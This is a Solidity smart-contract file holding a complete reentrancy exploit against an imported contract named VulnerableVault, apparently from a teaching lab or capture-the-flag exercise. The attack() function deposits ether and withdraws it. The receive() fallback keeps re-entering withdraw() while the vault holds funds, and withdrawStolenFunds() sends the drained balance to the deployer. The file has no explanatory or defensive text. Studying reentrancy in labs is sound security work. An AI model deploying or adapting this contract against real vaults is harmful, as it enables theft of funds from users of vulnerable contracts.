// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "./VulnerableVault.sol";

contract Attack {
    VulnerableVault public vault;
    address public owner;

    constructor(address _vault) {
        vault = VulnerableVault(_vault);
        owner = msg.sender;
    }

    receive() external payable {
        if (address(vault).balance >= 1 ether) {
            vault.withdraw();
        }
    }

    function attack() external payable {
        require(msg.value >= 1 ether, "Send at least 1 ETH");
        vault.deposit{value: msg.value}();
        vault.withdraw();
    }

    function withdrawStolenFunds() external {
        require(msg.sender == owner);
        payable(owner).transfer(address(this).balance);
    }
}
